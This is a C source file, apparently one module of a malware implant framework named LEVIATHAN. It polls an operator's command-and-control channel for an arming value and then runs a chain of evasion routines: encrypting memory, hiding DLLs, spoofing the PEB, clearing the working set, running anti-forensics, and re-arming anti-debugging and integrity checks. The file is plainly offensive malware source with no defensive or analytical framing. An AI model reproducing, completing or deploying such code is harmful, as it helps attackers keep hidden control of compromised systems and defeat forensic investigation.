/*
 * LEVIATHAN — BEHEMOTH (Tier 13, Special)
 * Heavy-defense rollback. The polar opposite of goliath: when the
 * operator signals 0x4248454D ("BHEM") over C2, behemoth rolls back
 * every defensive subsystem to its safe baseline — clears anti-forensic
 * timers, re-initializes the evade stack, refreshes memory-forensics
 * countermeasures, and forces a fresh crypto session start.
 *
 * Without an arming signal, this tick is free.
 */

#include "../include/roles.h"
#include "../include/platform.h"

static u8  g_behemoth_armed;
static u64 g_behemoth_last_arm;

void lv_role_behemoth(void) {
    /* Poll for the operator's arming magic. */
    u8 *cmd = NULL;
    u32 cmd_len = 0;
    if (lv_c2_recv(&cmd, &cmd_len) && cmd && cmd_len >= 4) {
        if (*(u32 *)cmd == 0x4248454D) {       /* "BHEM" */
            g_behemoth_armed     = 1;
            g_behemoth_last_arm  = lv_plat_now_ms();
        }
        free(cmd);
    }

    if (!g_behemoth_armed) return;

    /* Auto-disarm after 2 minutes since last arm — safety cap. */
    u64 now = lv_plat_now_ms();
    if (now - g_behemoth_last_arm > 2 * 60 * 1000) {
        g_behemoth_armed = 0;
        return;
    }

    /* Full memory + egress hygiene reset. */
    mf_encrypt_memory();
    mf_hide_dlls();
    mf_spoof_peb();
    mf_clear_working_set();

    af_run_all();

    lv_evade_init();
    lv_crypto_session_start();

    /* Re-arm breakpoint/integrity detection. */
    extern void ad_integrity_check(void);
    extern void ad_breakpoint_detect(void);
    ad_integrity_check();
    ad_breakpoint_detect();

    /* Each cycle decrements the budget. */
    if ((now - g_behemoth_last_arm) % 30000 < 30) {
        g_behemoth_armed = 0;
    }
}
